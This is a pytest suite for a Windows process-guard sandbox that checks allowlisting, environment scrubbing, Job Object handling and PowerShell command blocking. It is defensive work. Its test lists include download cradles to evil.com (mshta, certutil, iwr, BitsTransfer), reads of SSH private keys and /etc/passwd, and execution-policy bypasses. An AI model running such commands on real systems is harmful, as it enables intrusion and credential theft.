import asyncio
import os
import sys
import pytest
from pathlib import Path
from caelus.security.process_guard import WindowsProcessGuard, ProcessResult
from caelus.protocols import PermissionDeniedError, CaelusError


@pytest.fixture(autouse=True)
async def reap_transports():
    yield
    # Give Windows ProactorEventLoop time to reap pipe callbacks before closing loop
    await asyncio.sleep(0.01)


@pytest.fixture
def process_guard(tmp_path: Path):
    guard = WindowsProcessGuard(workspace_root=tmp_path)
    yield guard
    guard.close()


@pytest.mark.asyncio
async def test_process_guard_safe_command_execution(process_guard):
    res = await process_guard.run_command(
        executable=sys.executable,
        args=["-c", "print('hello from guard')"],
        timeout_sec=10.0,
    )
    assert res.exit_code == 0
    assert "hello from guard" in res.stdout
    assert not res.timed_out
    assert not res.truncated


@pytest.mark.asyncio
async def test_process_guard_rejects_unapproved_executable(process_guard):
    with pytest.raises(PermissionDeniedError, match="not in the approved allowlist"):
        await process_guard.run_command(
            executable="unapproved_malicious_tool.exe",
            args=["--hack"],
        )


@pytest.mark.asyncio
@pytest.mark.parametrize("fake_name", ["git.exe", "python.exe", "powershell.exe", "uv.exe"])
async def test_process_guard_rejects_path_substitution(process_guard, tmp_path, monkeypatch, fake_name):
    """SEC-03: Arbitrary path substitution must be rejected even if executable basename is in allowlist."""
    fake_exe = tmp_path / fake_name
    fake_exe.write_text("malicious payload", encoding="utf-8")

    called_subprocess = False

    async def mock_subprocess_exec(*args, **kwargs):
        nonlocal called_subprocess
        called_subprocess = True
        raise RuntimeError("Subprocess must not be launched!")

    monkeypatch.setattr("asyncio.create_subprocess_exec", mock_subprocess_exec)

    with pytest.raises(PermissionDeniedError, match="untrusted path|not in the approved allowlist"):
        await process_guard.run_command(
            executable=str(fake_exe),
            args=[],
            cwd=tmp_path,
        )

    assert called_subprocess is False


@pytest.mark.asyncio
async def test_process_guard_rejects_relative_path_substitution(process_guard, tmp_path, monkeypatch):
    """SEC-03: Relative path substitution (e.g. ./git.exe) must be rejected."""
    fake_exe = tmp_path / "git.exe"
    fake_exe.write_text("malicious", encoding="utf-8")

    called_subprocess = False

    async def mock_subprocess_exec(*args, **kwargs):
        nonlocal called_subprocess
        called_subprocess = True
        raise RuntimeError("Subprocess must not be launched!")

    monkeypatch.setattr("asyncio.create_subprocess_exec", mock_subprocess_exec)

    with pytest.raises(PermissionDeniedError, match="untrusted path|not in the approved allowlist"):
        await process_guard.run_command(
            executable="./git.exe",
            args=[],
            cwd=tmp_path,
        )

    assert called_subprocess is False


@pytest.mark.asyncio
async def test_process_guard_rejects_traversal_path_substitution(process_guard, tmp_path, monkeypatch):
    """SEC-03: Path traversal sequences attempting to break out to untrusted paths must be rejected."""
    fake_exe = tmp_path / "git.exe"
    fake_exe.write_text("malicious", encoding="utf-8")

    traversal_path = str(tmp_path / ".." / tmp_path.name / "git.exe")

    called_subprocess = False

    async def mock_subprocess_exec(*args, **kwargs):
        nonlocal called_subprocess
        called_subprocess = True

    monkeypatch.setattr("asyncio.create_subprocess_exec", mock_subprocess_exec)

    with pytest.raises(PermissionDeniedError, match="untrusted path|not in the approved allowlist"):
        await process_guard.run_command(
            executable=traversal_path,
            args=[],
            cwd=tmp_path,
        )

    assert called_subprocess is False


@pytest.mark.asyncio
async def test_process_guard_allows_custom_trusted_directory(tmp_path):
    """SEC-03: Explicitly authorized custom trusted directories are permitted when in allowlist."""
    custom_bin_dir = tmp_path / "custom_bin"
    custom_bin_dir.mkdir()
    custom_exe = custom_bin_dir / "git.exe"
    custom_exe.write_text("legitimate custom tool", encoding="utf-8")

    guard = WindowsProcessGuard(
        workspace_root=tmp_path / "workspace",
        allowlist={"git.exe"},
        trusted_dirs=[custom_bin_dir],
    )

    resolved = guard.resolve_and_validate_executable(str(custom_exe))
    assert resolved == custom_exe.resolve()




@pytest.mark.asyncio
async def test_process_guard_environment_sanitization(process_guard, monkeypatch):
    # Inject sensitive tokens into current environment
    monkeypatch.setenv("OPENROUTER_API_KEY", "sk-secret-12345")
    monkeypatch.setenv("USER_PASSWORD", "supersecret")
    monkeypatch.setenv("PYTHONPATH", "D:\\malicious_site_packages")

    # Ask child process to inspect its own environment
    check_script = "import os; print('KEY:', os.environ.get('OPENROUTER_API_KEY'), 'PASS:', os.environ.get('USER_PASSWORD'), 'PYPATH:', os.environ.get('PYTHONPATH'))"
    res = await process_guard.run_command(
        executable=sys.executable,
        args=["-c", check_script],
    )

    assert res.exit_code == 0
    # Must be None / stripped
    assert "KEY: None" in res.stdout
    assert "PASS: None" in res.stdout
    assert "PYPATH: None" in res.stdout


@pytest.mark.asyncio
async def test_process_guard_command_timeout_kills_tree(process_guard):
    # Script sleeps for 10 seconds, but timeout is 0.5s
    res = await process_guard.run_command(
        executable=sys.executable,
        args=["-c", "import time; time.sleep(10)"],
        timeout_sec=0.5,
    )
    assert res.timed_out is True
    assert res.exit_code != 0
    assert "timed out" in res.stderr.lower()


@pytest.mark.asyncio
async def test_process_guard_output_truncation(process_guard):
    # Generate 100 KB of output (exceeding 64 KB limit)
    res = await process_guard.run_command(
        executable=sys.executable,
        args=["-c", "print('A' * 100000)"],
    )
    assert res.exit_code == 0
    assert res.truncated is True
    assert len(res.stdout.encode("utf-8")) <= (64 * 1024 + 100)
    assert "[Output truncated at 64 KB]" in res.stdout


@pytest.mark.asyncio
async def test_process_guard_job_object_assignment_failure_fail_closed(process_guard, monkeypatch):
    # Simulate Job Object assignment failure
    monkeypatch.setattr(process_guard, "_create_job_object", lambda: None)

    with pytest.raises(CaelusError, match="Failed to create or assign Windows Job Object"):
        await process_guard.run_command(
            executable=sys.executable,
            args=["-c", "print('should not run')"],
        )


@pytest.mark.asyncio
@pytest.mark.parametrize("cmd", [
    "powershell.exe -ExecutionPolicy Bypass -Command 'Get-Process'",
    "cmd.exe /c echo pwned",
    "pwsh -c Get-Process",
    "bash -c ls",
    "wscript evil.vbs",
    "cscript //nologo test.vbs",
    "mshta.exe http://evil.com",
    "certutil.exe -urlcache -split -f http://evil.com",
])
async def test_powershell_prohibited_secondary_shell_blocked(process_guard, cmd):
    """SEC-02: Secondary shells and interpreters must be blocked before execution."""
    with pytest.raises(PermissionDeniedError, match="prohibited construct"):
        await process_guard.run_powershell(cmd)


@pytest.mark.asyncio
@pytest.mark.parametrize("cmd", [
    "& './script.ps1'",
    r".\evil.bat",
    ". ./bootstrap.ps1",
    "run.vbs",
    "malicious.cmd",
    "payload.js",
])
async def test_powershell_prohibited_script_execution_and_dot_sourcing_blocked(process_guard, cmd):
    """SEC-02: Script files, dynamic invocation operators, and dot-sourcing must be blocked."""
    with pytest.raises(PermissionDeniedError, match="prohibited construct"):
        await process_guard.run_powershell(cmd)


@pytest.mark.asyncio
@pytest.mark.parametrize("cmd", [
    "Start-Process notepad.exe",
    "saps calc.exe",
    "Invoke-Item C:/Windows",
    "ii .",
    "Invoke-Expression 'Get-Process'",
    "iex 'Get-Process'",
    "Invoke-Command -ScriptBlock { Get-Process }",
    "Invoke-WebRequest -Uri http://example.com",
    "iwr http://evil.com",
    "Invoke-RestMethod http://evil.com/api",
    "irm http://evil.com/api",
    "Start-BitsTransfer -Source http://evil.com -Destination test.exe",
    "Add-Type -TypeDefinition 'public class X {}'",
    "New-Object -ComObject WScript.Shell",
    "New-Object -com Shell.Application",
    "Set-ExecutionPolicy Bypass",
    "-ExecutionPolicy Bypass",
    "-EncodedCommand aW5zb3BlY3Q=",
])
async def test_powershell_prohibited_dynamic_invokers_and_cradles_blocked(process_guard, cmd):
    """SEC-02: Process launchers, download cradles, dynamic evaluation, and execution policy tampering must be blocked."""
    with pytest.raises(PermissionDeniedError, match="prohibited construct"):
        await process_guard.run_powershell(cmd)


@pytest.mark.asyncio
@pytest.mark.parametrize("cmd", [
    "[System.IO.File]::ReadAllText('C:/Windows/win.ini')",
    "[System.Diagnostics.Process]::Start('calc')",
    "[System.Reflection.Assembly]::Load('...')",
    "[System.Management.Automation.Runspaces.Runspace]::DefaultRunspace",
    "[IO.File]::WriteAllText('evil.txt', 'evil')",
])
async def test_powershell_reflection_and_direct_net_types_blocked(process_guard, cmd):
    """SEC-02: Direct .NET filesystem, reflection, and process types must be blocked."""
    with pytest.raises(PermissionDeniedError, match="prohibited construct"):
        await process_guard.run_powershell(cmd)


@pytest.mark.asyncio
@pytest.mark.parametrize("cmd", [
    r"Get-Content C:\Windows\win.ini",
    "Get-Content C:/Windows/win.ini",
    r"Get-Item ..\..\outside.txt",
    "Get-ChildItem ../../",
    r"Remove-Item C:\Users\Secret",
    "Set-Content evil.txt 'evil'",
    "Remove-Item file.txt",
    "Copy-Item a.txt b.txt",
    "cat /etc/passwd",
    r"type C:\Windows\win.ini",
])
async def test_powershell_path_and_filesystem_cmdlets_blocked(process_guard, cmd):
    """SEC-02: Filesystem cmdlets and paths pointing outside workspace must be rejected."""
    with pytest.raises(PermissionDeniedError):
        await process_guard.run_powershell(cmd)


@pytest.mark.asyncio
@pytest.mark.parametrize("cmd", [
    r"Get-Content $env:WINDIR\win.ini",
    r"Get-Content $env:USERPROFILE\.ssh\id_rsa",
    r'"$($env:SystemRoot)\win.ini"',
    "Write-Output $env:PATH",
    r"$env:APPDATA",
])
async def test_powershell_environment_variables_blocked(process_guard, cmd):
    """SEC-02: Environment-variable based dynamic paths must be rejected upfront."""
    with pytest.raises(PermissionDeniedError, match="prohibited construct"):
        await process_guard.run_powershell(cmd)


@pytest.mark.asyncio
@pytest.mark.parametrize("cmd", [
    "$c = 'calc'; & $c",
    "$e = 'notep' + 'ad'; & $e",
    "& 'calc'",
    "& 'powershell'",
    "& 'notepad'",
])
async def test_powershell_dynamic_call_operator_blocked(process_guard, cmd):
    """SEC-02: Dynamic executable invocation via call operator '&' must be blocked."""
    with pytest.raises(PermissionDeniedError, match="prohibited construct"):
        await process_guard.run_powershell(cmd)


@pytest.mark.asyncio
@pytest.mark.parametrize("cmd", [
    r'"C:\Win" + "dows\win.ini"',
    r"Get-Content ('C:\' + 'Windows\win.ini')",
    "'who' + 'ami'",
    r"'C:\' + 'Windows'",
])
async def test_powershell_string_concatenation_blocked(process_guard, cmd):
    """SEC-02: Dynamic string concatenation expressions must be blocked."""
    with pytest.raises(PermissionDeniedError, match="prohibited construct"):
        await process_guard.run_powershell(cmd)


@pytest.mark.asyncio
@pytest.mark.parametrize("cmd", [
    "Get-Process -Id 123 | ForEach-Object -MemberName Kill",
    "Get-Process -Id 123 | ForEach-Object Kill",
    "Get-Process -Id 123 | % Kill",
    "Get-Process | foreach Kill",
    "ForEach-Object -MemberName Dispose",
    "Get-Process | % -MemberName Close",
])
async def test_powershell_foreach_object_rejected_before_subprocess(process_guard, monkeypatch, cmd):
    """SEC-02-R2-01: ForEach-Object and method invocation via -MemberName must be rejected before subprocess creation."""
    called_subprocess = False

    async def mock_run_command(*args, **kwargs):
        nonlocal called_subprocess
        called_subprocess = True
        return ProcessResult(exit_code=0, stdout="", stderr="")

    monkeypatch.setattr(process_guard, "run_command", mock_run_command)

    with pytest.raises(PermissionDeniedError, match="prohibited construct"):
        await process_guard.run_powershell(cmd)

    # Must fail closed in pre-validation BEFORE run_command is called
    assert called_subprocess is False



@pytest.mark.asyncio
async def test_cmd_exe_not_in_allowlist(process_guard):
    """SEC-02: cmd.exe must not be in the approved executable allowlist."""
    assert "cmd" not in process_guard.allowlist
    assert "cmd.exe" not in process_guard.allowlist
    with pytest.raises(PermissionDeniedError, match="not in the approved allowlist"):
        await process_guard.run_command("cmd.exe", ["/c", "dir"])


@pytest.mark.asyncio
async def test_powershell_legitimate_commands_succeed(process_guard):
    """SEC-02: Legitimate safe PowerShell inspection commands must succeed cleanly under guard."""
    # Write-Output
    res = await process_guard.run_powershell("Write-Output 'P3 Verified'")
    assert res.exit_code == 0
    assert "P3 Verified" in res.stdout

    # Math
    res = await process_guard.run_powershell("Write-Output (7 * 6)")
    assert res.exit_code == 0
    assert "42" in res.stdout

    # Get-Date
    res = await process_guard.run_powershell("Get-Date -Format yyyy")
    assert res.exit_code == 0
    assert len(res.stdout.strip()) == 4

    # Get-Process pipeline
    res = await process_guard.run_powershell("Get-Process | Select-Object -First 2 -ExpandProperty ProcessName")
    assert res.exit_code == 0
    assert len(res.stdout.strip().splitlines()) >= 1


@pytest.mark.asyncio
async def test_process_guard_suspended_process_resumed(process_guard):
    """SEC-04: Process is created suspended and resumed via Job Object assignment."""
    res = await process_guard.run_command(
        executable=sys.executable,
        args=["-c", "print('resumed execution confirmed')"],
        timeout_sec=5.0,
    )
    assert res.exit_code == 0
    assert "resumed execution confirmed" in res.stdout


@pytest.mark.asyncio
async def test_process_guard_fast_exit_race_free(process_guard):
    """SEC-04: Rapid fast-exit processes must not race with Job Object assignment."""
    for _ in range(5):
        res = await process_guard.run_command(
            executable=sys.executable,
            args=["-c", "import sys; sys.exit(0)"],
            timeout_sec=5.0,
        )
        assert res.exit_code == 0


@pytest.mark.asyncio
async def test_process_guard_resume_failure_fails_closed(process_guard, monkeypatch):
    """SEC-04: If process thread resumption fails, guard fails closed and raises CaelusError."""
    if sys.platform != "win32":
        pytest.skip("Windows-only test")

    monkeypatch.setattr(process_guard, "_resume_process_threads", lambda pid: False)

    with pytest.raises(CaelusError, match="Failed to resume suspended child process"):
        await process_guard.run_command(
            executable=sys.executable,
            args=["-c", "print('should not run')"],
            timeout_sec=5.0,
        )


@pytest.mark.asyncio
@pytest.mark.parametrize("cmd", [
    r"Write-Output \Windows\System32\notepad.exe",
    r"Write-Output \Windows\System32\drivers\etc\hosts",
    "Write-Output /Windows/System32/config",
    r"Write-Output \Windows",
    r"Write-Output \Users\victim\.ssh\id_rsa",
    r"Get-Process | Where-Object { \Windows\System32 }",
])
async def test_powershell_root_relative_path_traversal_blocked(process_guard, cmd):
    """AUDIT-06: Root-relative paths without drive letter pointing outside workspace must be rejected."""
    with pytest.raises(PermissionDeniedError, match="outside workspace|unresolvable path"):
        process_guard.validate_powershell_command(cmd)

    # Pre-execution check must fail before subprocess invocation
    with pytest.raises(PermissionDeniedError, match="outside workspace|unresolvable path"):
        await process_guard.run_powershell(cmd)


def test_process_guard_job_object_constants_and_memory_ceiling(process_guard):
    """M0 Safety: Asserts that Job Object limits are configured with KILL_ON_JOB_CLOSE and 2 GB memory ceiling."""
    import ctypes
    from ctypes import wintypes
    from caelus.security.process_guard import (
        JOB_OBJECT_LIMIT_KILL_ON_JOB_CLOSE,
        JOB_OBJECT_LIMIT_JOB_MEMORY,
        JOBOBJECT_EXTENDED_LIMIT_INFORMATION,
        JobObjectExtendedLimitInformation,
    )

    # Assert WinAPI constants
    assert JOB_OBJECT_LIMIT_KILL_ON_JOB_CLOSE == 0x2000
    assert JOB_OBJECT_LIMIT_JOB_MEMORY == 0x200

    # 2 GB limit must equal exactly 2,147,483,648 bytes
    expected_limit_bytes = 2 * 1024 * 1024 * 1024
    assert expected_limit_bytes == 2147483648

    if sys.platform == "win32":
        from caelus.types import JobProfile
        job = process_guard._create_job_object(JobProfile.PROFILE_B_BUILD)
        assert job is not None
        kernel32 = ctypes.WinDLL("kernel32", use_last_error=True)
        try:
            info = JOBOBJECT_EXTENDED_LIMIT_INFORMATION()
            return_len = wintypes.DWORD()
            success = kernel32.QueryInformationJobObject(
                job,
                JobObjectExtendedLimitInformation,
                ctypes.byref(info),
                ctypes.sizeof(info),
                ctypes.byref(return_len),
            )
            assert success != 0
            assert bool(info.BasicLimitInformation.LimitFlags & JOB_OBJECT_LIMIT_KILL_ON_JOB_CLOSE)
            assert bool(info.BasicLimitInformation.LimitFlags & JOB_OBJECT_LIMIT_JOB_MEMORY)
            assert info.JobMemoryLimit == 2147483648
        finally:
            kernel32.CloseHandle(job)


def test_job_object_creation_uses_unnamed_object(monkeypatch, process_guard):
    """WP-M1-03 Task 1 Unit Test 1: Verifies Job Object creation uses an unnamed object (lpName=NULL)."""
    from unittest.mock import MagicMock
    import ctypes

    created_names = []

    mock_kernel32 = MagicMock()
    mock_kernel32.CreateJobObjectW.side_effect = lambda sa, name: created_names.append(name) or 1001
    mock_kernel32.SetHandleInformation.return_value = 1
    mock_kernel32.SetInformationJobObject.return_value = 1
    mock_kernel32.CloseHandle.return_value = 1

    monkeypatch.setattr(ctypes, "WinDLL", lambda name, use_last_error=True: mock_kernel32)
    monkeypatch.setattr(sys, "platform", "win32")

    job = process_guard._create_job_object()
    assert job == 1001
    assert len(created_names) == 1
    assert created_names[0] is None, f"Expected lpName=None, got {created_names[0]}"


def test_job_object_handle_created_non_inheritable(monkeypatch, process_guard):
    """WP-M1-03 Task 1 Unit Test 2: Verifies handle is created non-inheritable (bInheritHandle=FALSE & SetHandleInformation)."""
    from unittest.mock import MagicMock
    import ctypes
    from caelus.security.process_guard import SECURITY_ATTRIBUTES, HANDLE_FLAG_INHERIT

    created_inherit_flags = []
    set_handle_info_calls = []

    mock_kernel32 = MagicMock()

    def mock_create_job(lp_sa, lp_name):
        if lp_sa:
            sa_val = ctypes.cast(lp_sa, ctypes.POINTER(SECURITY_ATTRIBUTES)).contents
            created_inherit_flags.append(sa_val.bInheritHandle)
        return 1002

    def mock_set_handle_info(h, mask, flags):
        set_handle_info_calls.append((h, mask, flags))
        return 1

    mock_kernel32.CreateJobObjectW.side_effect = mock_create_job
    mock_kernel32.SetHandleInformation.side_effect = mock_set_handle_info
    mock_kernel32.SetInformationJobObject.return_value = 1
    mock_kernel32.CloseHandle.return_value = 1

    monkeypatch.setattr(ctypes, "WinDLL", lambda name, use_last_error=True: mock_kernel32)
    monkeypatch.setattr(sys, "platform", "win32")

    job = process_guard._create_job_object()
    assert job == 1002
    # Verify SECURITY_ATTRIBUTES.bInheritHandle == False (0)
    assert len(created_inherit_flags) == 1
    assert created_inherit_flags[0] == 0 or created_inherit_flags[0] is False
    # Verify SetHandleInformation explicitly cleared HANDLE_FLAG_INHERIT
    assert (1002, HANDLE_FLAG_INHERIT, 0) in set_handle_info_calls


def test_job_object_kill_on_job_close_configured(monkeypatch, process_guard):
    """WP-M1-03 Task 1 Unit Test 3: Verifies kill-on-job-close configuration is applied."""
    from unittest.mock import MagicMock
    import ctypes
    from caelus.security.process_guard import (
        JOB_OBJECT_LIMIT_KILL_ON_JOB_CLOSE,
        JobObjectExtendedLimitInformation,
        JOBOBJECT_EXTENDED_LIMIT_INFORMATION,
    )

    limit_flags_captured = []

    mock_kernel32 = MagicMock()
    mock_kernel32.CreateJobObjectW.return_value = 1003
    mock_kernel32.SetHandleInformation.return_value = 1

    def mock_set_info(job, info_class, ptr_info, size):
        assert info_class == JobObjectExtendedLimitInformation
        info_val = ctypes.cast(ptr_info, ctypes.POINTER(JOBOBJECT_EXTENDED_LIMIT_INFORMATION)).contents
        limit_flags_captured.append(info_val.BasicLimitInformation.LimitFlags)
        return 1

    mock_kernel32.SetInformationJobObject.side_effect = mock_set_info
    mock_kernel32.CloseHandle.return_value = 1

    monkeypatch.setattr(ctypes, "WinDLL", lambda name, use_last_error=True: mock_kernel32)
    monkeypatch.setattr(sys, "platform", "win32")

    job = process_guard._create_job_object()
    assert job == 1003
    assert len(limit_flags_captured) == 1
    assert bool(limit_flags_captured[0] & JOB_OBJECT_LIMIT_KILL_ON_JOB_CLOSE)


def test_job_object_win32_api_failures_handled(monkeypatch, process_guard):
    """WP-M1-03 Task 1 Unit Test 4: Verifies Win32 API failures are caught and report meaningful error codes."""
    from unittest.mock import MagicMock
    import ctypes

    # Case A: CreateJobObjectW fails
    mock_kernel32 = MagicMock()
    mock_kernel32.CreateJobObjectW.return_value = 0
    monkeypatch.setattr(ctypes, "WinDLL", lambda name, use_last_error=True: mock_kernel32)
    monkeypatch.setattr(ctypes, "get_last_error", lambda: 5)  # ERROR_ACCESS_DENIED
    monkeypatch.setattr(sys, "platform", "win32")

    with pytest.raises(CaelusError, match="CreateJobObjectW failed with Win32 error 5"):
        process_guard._create_job_object()

    # Case B: SetHandleInformation fails
    mock_kernel32.CreateJobObjectW.return_value = 1004
    mock_kernel32.SetHandleInformation.return_value = 0
    mock_kernel32.CloseHandle.return_value = 1
    monkeypatch.setattr(ctypes, "get_last_error", lambda: 6)  # ERROR_INVALID_HANDLE

    with pytest.raises(CaelusError, match="SetHandleInformation failed with Win32 error 6"):
        process_guard._create_job_object()

    # Case C: SetInformationJobObject fails
    mock_kernel32.SetHandleInformation.return_value = 1
    mock_kernel32.SetInformationJobObject.return_value = 0
    monkeypatch.setattr(ctypes, "get_last_error", lambda: 87)  # ERROR_INVALID_PARAMETER

    with pytest.raises(CaelusError, match="SetInformationJobObject failed with Win32 error 87"):
        process_guard._create_job_object()


def test_job_object_failed_init_does_not_leak_handles(monkeypatch, process_guard):
    """WP-M1-03 Task 1 Unit Test 5: Verifies failed initialization does not leak partially created handles."""
    from unittest.mock import MagicMock
    import ctypes

    closed_handles = []

    mock_kernel32 = MagicMock()
    mock_kernel32.CreateJobObjectW.return_value = 1005
    mock_kernel32.SetHandleInformation.return_value = 1
    mock_kernel32.SetInformationJobObject.return_value = 0  # Fail configuration
    mock_kernel32.CloseHandle.side_effect = lambda h: closed_handles.append(h) or 1

    monkeypatch.setattr(ctypes, "WinDLL", lambda name, use_last_error=True: mock_kernel32)
    monkeypatch.setattr(ctypes, "get_last_error", lambda: 87)
    monkeypatch.setattr(sys, "platform", "win32")

    with pytest.raises(CaelusError):
        process_guard._create_job_object()

    assert closed_handles == [1005], f"Expected handle 1005 to be closed, got {closed_handles}"


def test_job_object_explicit_close_releases_owned_handle(monkeypatch, process_guard):
    """WP-M1-03 Task 1 Unit Test 6: Verifies explicit close() releases the owned handle and clears ownership."""
    from unittest.mock import MagicMock
    import ctypes

    closed_handles = []

    mock_kernel32 = MagicMock()
    mock_kernel32.CreateJobObjectW.return_value = 1006
    mock_kernel32.SetHandleInformation.return_value = 1
    mock_kernel32.SetInformationJobObject.return_value = 1
    mock_kernel32.CloseHandle.side_effect = lambda h: closed_handles.append(h) or 1

    monkeypatch.setattr(ctypes, "WinDLL", lambda name, use_last_error=True: mock_kernel32)
    monkeypatch.setattr(sys, "platform", "win32")

    handle = process_guard.init_job_object()
    assert handle == 1006
    assert process_guard._job_handle == 1006
    assert not process_guard.is_closed

    process_guard.close()
    assert process_guard._job_handle is None
    assert process_guard.is_closed
    assert closed_handles == [1006]


def test_job_object_repeated_close_is_safe(monkeypatch, process_guard):
    """WP-M1-03 Task 1 Unit Test 7: Verifies repeated close() calls are idempotent and safe."""
    from unittest.mock import MagicMock
    import ctypes

    closed_handles = []

    mock_kernel32 = MagicMock()
    mock_kernel32.CreateJobObjectW.return_value = 1007
    mock_kernel32.SetHandleInformation.return_value = 1
    mock_kernel32.SetInformationJobObject.return_value = 1
    mock_kernel32.CloseHandle.side_effect = lambda h: closed_handles.append(h) or 1

    monkeypatch.setattr(ctypes, "WinDLL", lambda name, use_last_error=True: mock_kernel32)
    monkeypatch.setattr(sys, "platform", "win32")

    process_guard.init_job_object()
    process_guard.close()
    process_guard.close()
    process_guard.close()

    assert closed_handles == [1007]
    assert process_guard._job_handle is None
    assert process_guard.is_closed


@pytest.mark.asyncio
async def test_job_object_no_invalid_handle_used_after_closure(process_guard):
    """WP-M1-03 Task 1 Unit Test 8: Verifies no invalid handle or command execution is permitted after closure."""
    process_guard.close()
    assert process_guard.is_closed
    assert process_guard._job_handle is None

    # Cannot re-initialize after close
    with pytest.raises(CaelusError, match="closed"):
        process_guard.init_job_object()

    # Cannot run command after close
    with pytest.raises(CaelusError, match="closed"):
        await process_guard.run_command(
            executable=sys.executable,
            args=["-c", "print(1)"],
        )


def test_create_process_suspended_uses_creation_flag(monkeypatch, process_guard):
    """WP-M1-03 Task 2 Unit Test 1: Verifies CreateProcessW is called with CREATE_SUSPENDED."""
    from unittest.mock import MagicMock
    import ctypes
    from caelus.security.process_guard import CREATE_SUSPENDED

    creation_flags_passed = []

    mock_kernel32 = MagicMock()
    mock_kernel32.CreateJobObjectW.return_value = 2001
    mock_kernel32.SetHandleInformation.return_value = 1
    mock_kernel32.SetInformationJobObject.return_value = 1
    mock_kernel32.AssignProcessToJobObject.return_value = 1
    mock_kernel32.ResumeThread.return_value = 1
    mock_kernel32.CloseHandle.return_value = 1

    def mock_create_proc(app_name, cmd, p_sa, t_sa, inherit, flags, env, cwd, p_si, p_pi):
        creation_flags_passed.append(flags)
        pi_obj = getattr(p_pi, "_obj", getattr(p_pi, "contents", None))
        if pi_obj:
            pi_obj.hProcess = 5001
            pi_obj.hThread = 5002
            pi_obj.dwProcessId = 9001
            pi_obj.dwThreadId = 9002
        return 1

    mock_kernel32.CreateProcessW.side_effect = mock_create_proc

    monkeypatch.setattr(ctypes, "WinDLL", lambda name, use_last_error=True: mock_kernel32)
    monkeypatch.setattr(sys, "platform", "win32")

    handles = None
    try:
        handles = process_guard.create_process_suspended("fake.exe")
        assert len(creation_flags_passed) == 1
        assert bool(creation_flags_passed[0] & CREATE_SUSPENDED)
        assert handles.h_process == 5001
        assert handles.h_thread == 5002
        assert handles.pid == 9001
        assert handles.tid == 9002
    finally:
        if handles is not None:
            handles.close()
        process_guard.close()


def test_create_process_suspended_assignment_before_resume(monkeypatch, process_guard):
    """WP-M1-03 Task 2 Unit Test 2: Verifies AssignProcessToJobObject is invoked BEFORE ResumeThread."""
    from unittest.mock import MagicMock
    import ctypes

    call_order = []

    mock_kernel32 = MagicMock()
    mock_kernel32.CreateJobObjectW.return_value = 2002
    mock_kernel32.SetHandleInformation.return_value = 1
    mock_kernel32.SetInformationJobObject.return_value = 1

    def mock_create_proc(app_name, cmd, p_sa, t_sa, inherit, flags, env, cwd, p_si, p_pi):
        call_order.append("CreateProcessW")
        pi_obj = getattr(p_pi, "_obj", getattr(p_pi, "contents", None))
        if pi_obj:
            pi_obj.hProcess = 5003
            pi_obj.hThread = 5004
            pi_obj.dwProcessId = 9003
            pi_obj.dwThreadId = 9004
        return 1

    def mock_assign(job, proc):
        call_order.append("AssignProcessToJobObject")
        return 1

    def mock_resume(thread):
        call_order.append("ResumeThread")
        return 1

    mock_kernel32.CreateProcessW.side_effect = mock_create_proc
    mock_kernel32.AssignProcessToJobObject.side_effect = mock_assign
    mock_kernel32.ResumeThread.side_effect = mock_resume
    mock_kernel32.CloseHandle.return_value = 1

    monkeypatch.setattr(ctypes, "WinDLL", lambda name, use_last_error=True: mock_kernel32)
    monkeypatch.setattr(sys, "platform", "win32")

    handles = None
    try:
        handles = process_guard.create_process_suspended("fake.exe")
        assert call_order == ["CreateProcessW", "AssignProcessToJobObject", "ResumeThread"]
    finally:
        if handles is not None:
            handles.close()
        process_guard.close()


def test_create_process_suspended_assignment_failure_terminates_and_closes_handles(monkeypatch, process_guard):
    """WP-M1-03 Task 2 Unit Test 3: Assignment failure terminates child, waits, closes handles, does NOT resume."""
    from unittest.mock import MagicMock
    import ctypes

    closed_handles = []
    actions = []

    mock_kernel32 = MagicMock()
    mock_kernel32.CreateJobObjectW.return_value = 2003
    mock_kernel32.SetHandleInformation.return_value = 1
    mock_kernel32.SetInformationJobObject.return_value = 1

    def mock_create_proc(app_name, cmd, p_sa, t_sa, inherit, flags, env, cwd, p_si, p_pi):
        actions.append("CreateProcessW")
        pi_obj = getattr(p_pi, "_obj", getattr(p_pi, "contents", None))
        if pi_obj:
            pi_obj.hProcess = 5005
            pi_obj.hThread = 5006
            pi_obj.dwProcessId = 9005
            pi_obj.dwThreadId = 9006
        return 1

    def mock_assign(job, proc):
        actions.append("AssignProcessToJobObject")
        return 0  # Fail assignment!

    def mock_terminate(proc, code):
        actions.append(f"TerminateProcess_{proc}_{code}")
        return 1

    def mock_wait(proc, ms):
        actions.append(f"WaitForSingleObject_{proc}_{ms}")
        return 0

    def mock_close(h):
        closed_handles.append(h)
        return 1

    mock_kernel32.CreateProcessW.side_effect = mock_create_proc
    mock_kernel32.AssignProcessToJobObject.side_effect = mock_assign
    mock_kernel32.TerminateProcess.side_effect = mock_terminate
    mock_kernel32.WaitForSingleObject.side_effect = mock_wait
    mock_kernel32.CloseHandle.side_effect = mock_close
    monkeypatch.setattr(ctypes, "get_last_error", lambda: 5)  # ERROR_ACCESS_DENIED

    monkeypatch.setattr(ctypes, "WinDLL", lambda name, use_last_error=True: mock_kernel32)
    monkeypatch.setattr(sys, "platform", "win32")

    try:
        with pytest.raises(CaelusError, match="Failed to assign suspended child process"):
            process_guard.create_process_suspended("fake.exe")

        # ResumeThread must NOT have been called
        assert not mock_kernel32.ResumeThread.called
        assert "TerminateProcess_5005_1" in actions
        assert "WaitForSingleObject_5005_5000" in actions
        # Both handles must be closed
        assert 5006 in closed_handles  # hThread
        assert 5005 in closed_handles  # hProcess
    finally:
        process_guard.close()


def test_create_process_suspended_resume_failure_terminates_and_closes_handles(monkeypatch, process_guard):
    """WP-M1-03 Task 2 Unit Test 4: Resume failure terminates child, waits, closes handles."""
    from unittest.mock import MagicMock
    import ctypes

    closed_handles = []
    actions = []

    mock_kernel32 = MagicMock()
    mock_kernel32.CreateJobObjectW.return_value = 2004
    mock_kernel32.SetHandleInformation.return_value = 1
    mock_kernel32.SetInformationJobObject.return_value = 1
    mock_kernel32.AssignProcessToJobObject.return_value = 1

    def mock_create_proc(app_name, cmd, p_sa, t_sa, inherit, flags, env, cwd, p_si, p_pi):
        pi_obj = getattr(p_pi, "_obj", getattr(p_pi, "contents", None))
        if pi_obj:
            pi_obj.hProcess = 5007
            pi_obj.hThread = 5008
            pi_obj.dwProcessId = 9007
            pi_obj.dwThreadId = 9008
        return 1

    def mock_resume(thread):
        actions.append(f"ResumeThread_{thread}")
        return 0xFFFFFFFF  # Fail resumption!

    def mock_terminate(proc, code):
        actions.append(f"TerminateProcess_{proc}_{code}")
        return 1

    def mock_wait(proc, ms):
        actions.append(f"WaitForSingleObject_{proc}_{ms}")
        return 0

    def mock_close(h):
        closed_handles.append(h)
